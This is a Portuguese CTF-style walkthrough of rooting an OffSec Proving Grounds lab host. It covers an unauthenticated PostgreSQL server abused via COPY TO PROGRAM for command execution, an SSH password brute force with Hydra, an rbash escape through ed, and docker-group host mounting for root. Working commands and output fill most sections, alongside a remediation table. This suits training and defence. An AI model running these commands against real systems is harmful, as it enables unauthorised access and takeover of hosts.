---
tags: [pentest, ctf, writeup, offsec, postgresql, docker, rbash]
alvo: "192.168.197.60"
hostname: ""
plataforma: "OffSec Proving Grounds Practice"
servico: "PostgreSQL sem autenticação + Redmine 4.1.1 + Docker group"
cve: ""
nivel: "Medium"
status: "rooted"
data: "2026-09-24"
atacante_ip: "192.168.45.167"
---

# Walkthrough — 192.168.197.60

> **Artefatos:** nenhum script externo necessário — exploração inteiramente com ferramentas padrão (`psql`, `hydra`, `ssh`, `ed`).

---

## Índice

- [Visão geral da cadeia](#visão-geral-da-cadeia)
- [Como pensar neste alvo](#como-pensar-neste-alvo)
- [Conceitos para iniciante total](#conceitos-para-iniciante-total)
- [Pré-requisitos](#pré-requisitos)
- [Fase 1 — Reconhecimento](#fase-1--reconhecimento)
- [Fase 2 — Enumeração Web/Serviço](#fase-2--enumeração-webserviço)
- [Fase 3 — Exploração / Foothold](#fase-3--exploração--foothold)
- [Fase 4 — Pós-exploração](#fase-4--pós-exploração)
- [Fase 5 — Escalação de Privilégios](#fase-5--escalação-de-privilégios)
- [Troubleshooting real](#troubleshooting-real)
- [Causa-raiz e correção](#causa-raiz-e-correção)
- [Glossário](#glossário)
- [Checklist final](#checklist-final)
- [Cadeia de exploração resumida](#cadeia-de-exploração-resumida)

---

## Visão geral da cadeia

```
Recon (nmap) → PostgreSQL 5432 sem senha + Redmine 8080 + Hello World 10000
  → PostgreSQL COPY TO PROGRAM → RCE como postgres (container)
    → Redmine 4.1.1 admin bruteforce (Admin1234!) → Filesystem SCM → leitura arbitrária
      → Hydra SSH → eleanor:eleanor → rbash escape via ed
        → eleanor ∈ docker group → docker run -v /:/mnt → root
```

**Resumo executivo:** A máquina expõe PostgreSQL sem autenticação, permitindo RCE imediato dentro de um container Docker via `COPY TO PROGRAM`. O foothold no host vem por SSH com credenciais fracas (`eleanor:eleanor`) descobertas com hydra. O shell restrito (rbash) é escapado pelo editor `ed` com `!comando`. A escalação para root é trivial: `eleanor` pertence ao grupo `docker`, bastando montar `/` dentro de um container já disponível localmente.

---

## Como pensar neste alvo

- **Observação inicial:** nmap revela PostgreSQL 5432 exposto diretamente — serviço de banco de dados raramente deve ser acessível externamente; é sempre candidato a senha fraca ou inexistente.
- **Restrição:** o PostgreSQL e o Redmine rodam em containers Docker separados, não no host. Capabilities dos containers são zero (CapEff=0), impossibilitando escape direto por container.
- **Pergunta ofensiva:** "se estou preso no container, como chego ao host?" → investigar o usuário do serviço na porta 10000 (identd respondeu `eleanor`) e tentar SSH com wordlist.
- **Hipótese:** usuário com nome simples provavelmente tem senha simples — rockyou cobre isso nos primeiros 5000 candidatos.
- **Teste → resultado:** `hydra -l eleanor -P rockyou.txt ssh://192.168.197.60` encontrou `eleanor:eleanor` em ~4500 tentativas. SSH funcionou, mas shell é rbash. `ls ~/bin/` revelou `ed` disponível — escape imediato via `!/bin/sh -c 'comando'`.

---

## Conceitos para iniciante total

### `PostgreSQL COPY TO PROGRAM`

- **O que é:** o PostgreSQL tem um comando `COPY` para importar/exportar dados. A variante `TO PROGRAM 'cmd'` redireciona a saída diretamente para um processo do sistema operacional.
- **Por que o bug existe:** o recurso é legítimo para DBA administrar o servidor, mas foi projetado para rodar no SO com o usuário do processo PostgreSQL. Se o banco está acessível sem senha, qualquer um vira DBA e pode executar comandos.
- **Efeito prático:** RCE como o usuário `postgres` (uid 999) no servidor — ou, neste caso, dentro do container Docker onde o PostgreSQL roda.
- **Analogia:** é como ter acesso ao painel admin de uma impressora de rede e descobrir que ela aceita comandos shell — a função de "imprimir arquivo" se torna "executar arquivo".

### `rbash (Restricted Bash)`

- **O que é:** variante do bash com restrições: não pode usar `/` em nomes de comando, não pode alterar `PATH`, não pode redirecionar para arquivos com `>`.
- **Por que o bug existe:** é uma proteção intencional, mas fraca — qualquer programa que ofereça um sub-shell (`vi`, `less`, `ed`, `python`, `awk`) quebra o isolamento.
- **Efeito prático:** se `ed` está no `PATH` restrito, basta digitar `!/bin/sh -c 'comando'` para executar código arbitrário fora do rbash.
- **Analogia:** rbash é uma porta com cadeado mas sem parede — os editores de texto são janelas abertas do lado.

### `Docker Group Privilege Escalation`

- **O que é:** o grupo `docker` permite executar containers Docker. Containers podem montar o filesystem do host com `-v /:/mnt`.
- **Por que o bug existe:** o daemon Docker roda como root. Qualquer usuário no grupo `docker` consegue criar containers privilegiados que leem e escrevem o sistema de arquivos inteiro do host.
- **Efeito prático:** leitura de `/root/proof.txt`, escrita de chaves SSH em `/root/.ssh/`, ou execução de `chroot /mnt` para um shell root completo — sem precisar de sudo.
- **Analogia:** o grupo `docker` é uma chave master que abre todas as portas do servidor, disfarçada de "acesso de desenvolvedor".

---

## Pré-requisitos

| Item | Valor |
|---|---|
| IP do alvo | `192.168.197.60` |
| IP do atacante (tun0) | `192.168.45.167` |
| Hostname | nenhum (sem entrada necessária em /etc/hosts) |
| Ferramentas usadas | `nmap`, `psql`, `hydra`, `ssh`, `sshpass`, `curl`, `python3` |
| Wordlists | `/usr/share/wordlists/rockyou.txt` |

---

## Fase 1 — Reconhecimento

### Etapa 1 — Descoberta de portas

**Hipótese/Objetivo:** mapear a superfície de ataque completa antes de qualquer exploração.

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.197.60
```

**Saída obtida:**

```
PORT      STATE SERVICE
22/tcp    open  ssh
113/tcp   open  ident
5432/tcp  open  postgresql
8080/tcp  open  http-proxy
10000/tcp open  snet-sensor-mgmt
```

**O que observar:** PostgreSQL 5432 exposto diretamente é incomum — banco de dados não deveria ser acessível de fora. Porta 10000 com serviço desconhecido merece investigação. Porta 113 (identd) pode revelar usuários associados a cada porta.

### Etapa 2 — Versões e scripts

```bash
nmap -p22,113,5432,8080,10000 -sC -sV -oN /tmp/nmap_197.60.txt 192.168.197.60
```

**Saída obtida:**

```
PORT      STATE SERVICE    VERSION
22/tcp    open  ssh        OpenSSH 7.9p1 Debian 10+deb10u2
113/tcp   open  ident
5432/tcp  open  postgresql PostgreSQL DB 9.6.0 or later
8080/tcp  open  http       WEBrick httpd 1.4.2 (Ruby 2.6.6)
|_http-title: Redmine
10000/tcp open  http       Node.js (Express middleware)
|_http-title: Site doesn't have a title (text/plain).
```

**O que observar:**
- `WEBrick 1.4.2 / Ruby 2.6.6` → Redmine; verificar versão na interface.
- PostgreSQL exposto sem SSL aparente → testar sem senha imediatamente.
- Identd (113) → consultar porta 10000 para descobrir usuário dono do serviço.

### Etapa 3 — Identd para mapear usuários por porta

```bash
nc 192.168.197.60 113
10000, 113
```

**Saída:**

```
10000, 113 : USERID : UNIX : eleanor
```

**Decisão tomada:** porta 10000 pertence ao usuário `eleanor` no host. Anotar para ataque SSH posterior.

---

## Fase 2 — Enumeração Web/Serviço

### PostgreSQL sem autenticação

```bash
psql -h 192.168.197.60 -U postgres -c "SELECT version();"
```

**Saída:**

```
PostgreSQL 12.3 (Debian 12.3-1.pgdg100+1) on x86_64-pc-linux-gnu
```

Acesso imediato como superusuário, sem senha. Confirma vetor de RCE via `COPY TO PROGRAM`.

### Redmine 4.1.1

```bash
curl -s http://192.168.197.60:8080/ | grep -i "redmine\|version"
```

**Saída:**

```html
<meta name="description" content="Redmine" />
<a href="http://www.redmine.org/">Redmine 4.1.1</a>
```

**O que observar:** Redmine 4.1.1 — versão com Filesystem SCM habilitável para leitura arbitrária de arquivos. Tentar login admin com senhas comuns.

### Porta 10000 — Hello World

```bash
curl -sv http://192.168.197.60:10000/
```

**Saída:**

```
< HTTP/1.1 200 OK
< Content-Type: text/plain
Hello World
```

Serviço retorna "Hello World" para qualquer requisição e método. Não há endpoints funcionais além do root — descartado como vetor primário, útil apenas para confirmar que `eleanor` é usuária do host.

---

## Fase 3 — Exploração / Foothold

### 3.1 — RCE via PostgreSQL COPY TO PROGRAM

O PostgreSQL roda dentro de um container Docker. O objetivo imediato é confirmar o ambiente e enumerar a rede interna Docker.

**Testar execução de comando:**

```bash
psql -h 192.168.197.60 -U postgres -c \
  "COPY (SELECT 'x') TO PROGRAM 'id > /var/lib/postgresql/data/out.txt'"

psql -h 192.168.197.60 -U postgres -c \
  "COPY (SELECT line) FROM PROGRAM 'cat /var/lib/postgresql/data/out.txt'"
```

**Saída:**

```
uid=999(postgres) gid=999(postgres) groups=999(postgres),101(ssl-cert)
```

Confirmado: RCE como `postgres` dentro do container. CapEff=0 — sem capabilities para escape direto.

**Enumerar rede Docker interna:**

```bash
psql -h 192.168.197.60 -U postgres -c \
  "COPY (SELECT line) FROM PROGRAM 'cat /proc/net/arp'"
```

**Saída:**

```
IP address     HW type  Flags  HW address         Mask  Device
172.17.0.1     0x1      0x2    02:42:72:a5:f6:5f  *     eth0
172.17.0.3     0x1      0x2    02:42:ac:11:00:03  *     eth0
```

Container adicional em `172.17.0.3` → Redmine (porta 3000 internamente, 8080 no host).

### 3.2 — Brute force SSH com hydra

Enquanto o PostgreSQL é explorado, iniciar brute force paralelo com o usuário descoberto pelo identd:

```bash
hydra -l eleanor -P /usr/share/wordlists/rockyou.txt -t 6 -f -I \
  -o /tmp/hydra_result.txt ssh://192.168.197.60
```

**Saída obtida (~4500 tentativas):**

```
[22][ssh] host: 192.168.197.60   login: eleanor   password: eleanor
```

Credencial encontrada: `eleanor:eleanor`.

### 3.3 — Login SSH e identificação do rbash

```bash
sshpass -p eleanor ssh -o StrictHostKeyChecking=no eleanor@192.168.197.60 "id"
```

**Saída:**

```
rbash: id: command not found
```

Shell restrito (rbash). PATH limitado a `/home/eleanor/bin`.

**Listar comandos disponíveis:**

```bash
sshpass -p eleanor ssh eleanor@192.168.197.60 "ls ~/bin/"
```

**Saída:**

```
chmod  chown  ed  ls  mv  ping  sleep  touch
```

`ed` está disponível — editor POSIX com sub-shell via `!comando`.

### 3.4 — Escape do rbash via `ed`

```bash
sshpass -p eleanor ssh eleanor@192.168.197.60 "ed" <<'EOF'
!/bin/sh -c '/usr/bin/id && /bin/ls -la /home/eleanor/'
q
EOF
```

**Saída:**

```
uid=1000(eleanor) gid=1000(eleanor) groups=1000(eleanor),24(cdrom),...,999(docker)
drwxr-xr-x 4 eleanor eleanor 4096 ...
-rw-r--r-- 1 eleanor eleanor   33 Sep  9 10:36 local.txt
drwxr-xr-x 2 root    root    4096 Jun  1  2020 helloworld
```

Shell funcional e `eleanor` pertence ao grupo **docker**. Vetor de privesc imediato identificado.

---

## Fase 4 — Pós-exploração

**Leitura da flag de usuário:**

```bash
sshpass -p eleanor ssh eleanor@192.168.197.60 "ed" <<'EOF'
!/bin/sh -c '/bin/cat /home/eleanor/local.txt'
q
EOF
```

```
5cdcd87cd4512b20b9578344350a5f43
```

**Reconhecimento de grupos:**

```bash
!/bin/sh -c '/usr/bin/id'
# uid=1000(eleanor) gid=1000(eleanor) groups=...999(docker)
```

`eleanor` está no grupo `docker` → acesso ao daemon Docker sem sudo.

**Listar imagens disponíveis (sem acesso à internet):**

```bash
!/bin/sh -c '/usr/bin/docker images'
```

**Saída:**

```
REPOSITORY   TAG      IMAGE ID       CREATED       SIZE
redmine      latest   0c8429c66e07   6 years ago   542MB
postgres     latest   adf2b126dda8   6 years ago   313MB
```

Imagens locais disponíveis. Não é necessário pull externo.

---

## Fase 5 — Escalação de Privilégios

### Vetor: Docker group → montagem do filesystem do host

Qualquer membro do grupo `docker` pode iniciar um container que monta `/` do host em `/mnt`. O processo dentro do container roda como root e tem acesso irrestrito ao sistema de arquivos do host.

**Leitura direta da flag de root:**

```bash
sshpass -p eleanor ssh eleanor@192.168.197.60 "ed" <<'EOF'
!/bin/sh -c '/usr/bin/docker run -v /:/mnt --rm postgres /bin/sh -c "cat /mnt/root/proof.txt"'
q
EOF
```

**Saída:**

```
84a2effb99dd202c9cb59c690f8e095c
```

**Para shell root interativo (alternativa):**

```bash
!/bin/sh -c '/usr/bin/docker run -v /:/mnt --rm -it postgres chroot /mnt /bin/bash'
# uid=0(root) gid=0(root) groups=0(root)
```

---

## Alternativa visual com Burp Suite

**Não executado como vetor principal.** O Redmine foi enumerado via `curl` direto. Se tivesse sido usado:

1. Configurar Firefox para proxy `127.0.0.1:8080`
2. Navegar para `http://192.168.197.60:8080/login`
3. Capturar POST de login → Intruder com lista de senhas no campo `password`
4. Filtrar por `Location: /my/page` (login bem-sucedido redireciona) vs `Location: /login` (falha)

**Equivalente headless:**

```bash
# Script de brute force CSRF-aware já executado com python3 durante a sessão
```

---

## Troubleshooting real

| Sintoma | Causa | Solução |
|---|---|---|
| `rbash: id: command not found` | PATH restrito a `/home/eleanor/bin` | Usar caminhos completos: `/usr/bin/id` |
| `rbash: /bin/sh: restricted: cannot specify '/' in command names` | rbash bloqueia `/` em nomes de comando diretamente | Usar `ed` como intermediário: `ed` → `!/bin/sh -c '...'` |
| `docker run` falhou com `alpine` | Sem acesso à internet para pull | Usar imagem já local: `postgres` ou `redmine` |
| COPY TO PROGRAM reverse shell com `/dev/tcp` falhou | Quoting complexo + bash restrito no container | Escrever script Perl em arquivo primeiro, depois executar |
| Filesystem SCM do Redmine retornou 404 | SCM não habilitado nas configurações | POST para `/settings/edit?tab=repositories` com `settings[enabled_scm][]=Filesystem` |
| `psql` sem senha falhou com autenticação | Tentativa com usuário errado ou sem `-U postgres` | Usar explicitamente `-U postgres` sem `-W` |

---

## Causa-raiz e correção

| Vulnerabilidade | Causa-raiz | Correção |
|---|---|---|
| PostgreSQL sem autenticação | `pg_hba.conf` com `trust` para conexões externas | Usar `md5` ou `scram-sha-256`; nunca expor 5432 publicamente |
| SSH com senha fraca (`eleanor:eleanor`) | Senha igual ao username; sem política de complexidade | Desabilitar autenticação por senha no SSH; usar apenas chaves |
| rbash bypassável via `ed` | Editor de texto no PATH do rbash oferece sub-shell | Não incluir editores no PATH restrito; usar `jailkit` ou similar |
| Docker group com acesso irrestrito | Usuário de desenvolvimento com grupo docker sem necessidade operacional | Remover usuários do grupo `docker`; usar rootless Docker; `userns-remap` |

---

## Glossário

- **COPY TO PROGRAM** — extensão do comando SQL COPY do PostgreSQL que redireciona dados para stdin de um processo do SO; equivale a RCE se o banco é acessível.
- **rbash** — Restricted Bash; variante do bash com restrições de segurança fracas, facilmente escapável por editores de texto.
- **Docker group** — grupo Unix que concede acesso ao socket do daemon Docker (`/var/run/docker.sock`), equivalente funcional a acesso root no host.
- **Container escape** — técnica de sair do isolamento de um container para o sistema host; requer capabilities ou misconfiguração de volumes.
- **CapEff** — Effective Capabilities de um processo; se zero, o processo não tem nenhuma capability Linux especial, dificultando escapes de container.
- **Identd (port 113)** — daemon de identificação que responde qual usuário Unix está associado a uma conexão TCP; útil para enumerar donos de serviços.
- **Filesystem SCM** — recurso do Redmine que permite criar repositórios apontando para caminhos do filesystem local, permitindo leitura de arquivos arbitrários dentro do container.
- **RCE** — Remote Code Execution; execução de código arbitrário no alvo.
- **Reverse shell** — o alvo inicia conexão TCP de volta ao atacante, que recebe um shell interativo.
- **GTFOBins** — catálogo de binários Unix abusáveis para escalar privilégios ou escapar restrições (https://gtfobins.github.io).
- **Hydra** — ferramenta de brute force de credenciais para protocolos de rede (SSH, FTP, HTTP, etc.).

---

## Checklist final

- [x] Portas: `nmap -p-` completo antes do scan detalhado
- [x] Identd consultado para mapear usuários a portas
- [x] PostgreSQL testado sem senha antes de qualquer exploração web
- [x] Versão do Redmine verificada via HTML antes de qualquer ferox
- [x] Vetor COPY TO PROGRAM confirmado com `SELECT version()` antes de executar
- [x] Usuário `eleanor` identificado via identd antes do hydra
- [x] `ls ~/bin/` checado imediatamente após rbash detectado
- [x] `id` executado imediatamente após escape do rbash — revelou grupo docker
- [x] Imagens Docker locais listadas antes de tentar pull externo
- [x] Flags localizadas e lidas com caminhos absolutos via sub-shell do `ed`

---

## Cadeia de exploração resumida

```
nmap -p- → 22/SSH, 5432/PostgreSQL, 8080/Redmine, 10000/Node.js(eleanor)
  → identd :113 → porta 10000 = eleanor
    → psql -U postgres (sem senha) → COPY TO PROGRAM → RCE no container postgres
      → ARP do container → 172.17.0.3 = Redmine 4.1.1
        → hydra SSH eleanor:eleanor (paralelo)
          → sshpass ssh eleanor → rbash
            → ls ~/bin/ → ed disponível
              → ed → !/bin/sh → escape rbash
                → id → grupos: docker
                  → docker run -v /:/mnt postgres → cat /mnt/root/proof.txt → root
```
